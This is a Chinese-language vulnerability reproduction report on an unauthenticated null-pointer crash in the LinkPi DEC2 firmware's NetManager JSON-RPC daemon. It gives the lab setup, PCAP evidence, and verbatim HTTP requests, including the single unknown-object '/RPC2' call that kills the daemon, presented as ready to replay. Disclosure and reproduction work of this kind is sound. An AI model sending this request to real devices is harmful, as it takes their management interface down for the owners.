# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi DEC2 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DEC2（SigmaStar SS626V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`）
- 组件：`/link/bin/NetManager`（aarch64 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call` 在 method 名未找到对象/方法的分支把结果指针写 0，随后对空指针解引用 → SIGSEGV。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权。
  - 与 Monitor 入口（`VULN-jsonrpc-null-deref-dos`，`/RPC6`）是同一个 `libLinkBase` 缺陷的两条入口；本条登记 NetManager（`/RPC2`）入口。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未知对象（如 `rpcz_xxxx.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后同一 method 与基线 `net.getState` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`net.getState` → 200 JSON-RPC result（NetManager 注册了 `net` 对象）。
  - 对照：`net.no_such_function_zz` → 200 JSON-RPC result/error（已知对象 + 未知函数不崩）。
  - 触发后：`net.getState` 再请求返回 502（daemon 已崩，容器内没有 app.sh 守护循环）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `1d2d05c93dab8a9d90068cbc41e73a3a9bb6a762180727c17e4e3b7a7b97c8dc`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager（`. /etc/profile; /link/bin/NetManager`）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-dec2-20260930.zip`（223,038,475 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS626/rootfs/rootfs-dec2-20260930.zip`；
  需经代理下载）
  - zip sha256：`41dff0f6df8babbb1bc5496e0eb0726ddb6238a581df506d90f3d18abdcf144f`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    3765 chunks，485,884,056 字节）sha256：`456b1eefb89f55c83375412e3d673191291a3ca053b14c7fc4526833764c8122`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB / 1,048,576,000 字节，
    sha256 `e0b7d626cf2b78b95e4d623a7b6632955ad7a22b83de32dcfef1a5b60595628c`）→ `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。macOS 上 debugfs rdump 对 `var/run/crond.reboot`（ext4 里 mode 000）报 xattr 权限错误，
    该运行时空标记文件 `chmod 644` 后进镜像（唯一的 rootfs 树权限改动，非厂商二进制/配置）。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930、ENC4S 20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 的共享文件与 ENC2V2（SS528V100）逐字节一致（DEC2 少 ENC2V2 才有的厂商残留
    `.nginx_dev.conf.swp` 与两个 `.default` 副本）。`/link/shell` 与 ENC2V2（SS528V100）几乎一致，
    差异为：DEC2 无 `cron.sh`、无 `.fusb.sh.swp`，`init/chip.sh` 换成 SS626V100 的初始化序列
    （`./load626v100 -i` 与 DEC2 的 bspmm）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-dec2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64，动态链接**（glibc **2.31**，
    `/lib/ld-linux-aarch64.so.1`）。厂商 nginx / php-fpm / NetManager / Monitor 都是动态链接的 aarch64 二进制，
    在 arm64 宿主内核上**直接原生运行**（无需 qemu-aarch64-static；镜像里仍带了 qemu-aarch64-static 作为
    entry.sh 的回退路径，本机未触发）。这与同批 ENC2V2（SS528V100）的静态自解包二进制必须走 qemu 不同，
    也因此 nginx 进程 `comm` 是 `nginx`（不是 qemu-*-static）。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP **7.3.29**，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS626V100**（本批首个该芯片机型；ENC2V2 SS528V100 / ENC4S SS524V100 为同家族其它芯片），
     **ARM aarch64**（glibc 2.31）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 的共享文件与同批 ENC2V2（SS528V100）逐字节一致
     → Web 层根因原样存在；
  3. **BusyBox v1.32.1**（2024-01-29 11:27:06 CST，md5 `e4381e960900d8661b575b79f58bb9f6`；ENC2V2 为 v1.31.1）；
  4. **PHP 7.3.29**（ENC2V2 为 8.0.28）→ `VULN-lph-login-typejuggling-auth-bypass` 在此版本上仍可达（见该条报告）；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS626V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）——比 ENC2V2 少 TFT、gdb；
  7. `/etc/group`：`root::0:`、`audio:x:0:audio`（两个条目的 gid 都是 0）→ 厂商 `/bin/busybox id`
     输出 `uid=0(root) gid=0(root) groups=0(root)`，而实验室用的静态 `/hostbin/busybox id` 解析出
     `uid=0(root) gid=0(audio) groups=0(audio)`（同机两种解析并存；gid 都是 0）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`DEC2`，model=`DEC2`，chip=`SS626V100`，`gpio.type`=sysfs、`gpio.name`=`gpio1_2`、
     `gpio.mux`=`bspmm 0x0102F0028 0x1210`、`gpio.index`=`10`；`interfaceV` 为空（解码器，无视频采集输入）；
     capability 声明 `decode.channels=32`、`maxInput=4K30`、`maxOutput=4K60`。
- **与真实设备的差异**：设备内核/驱动/视频解码未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（等价于真机 init.sh 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dec2_20260930 linkpi-dec2:20260930
PORT=$(docker port linkpi_dec2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_dec2_20260930 /hostbin/busybox sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=68c359a3f4b852b0ccb52064fd4b8843; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_c4eeca5a.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-edbcecfc90bfa8524409f4fd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=7ccfdcb98c272b4f87f74390d1d553b7; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `1d2d05c93dab8a9d90068cbc41e73a3a9bb6a762180727c17e4e3b7a7b97c8dc`
- nonce：`RV-edbcecfc90bfa8524409f4fd`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57990`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_c4eeca5a.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端未逐个实测。
- 真机 app.sh start_monitor 每 3 秒拉起 NetManager 的恢复窗口未实测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_dec2_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同根因已交付（DP01）：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
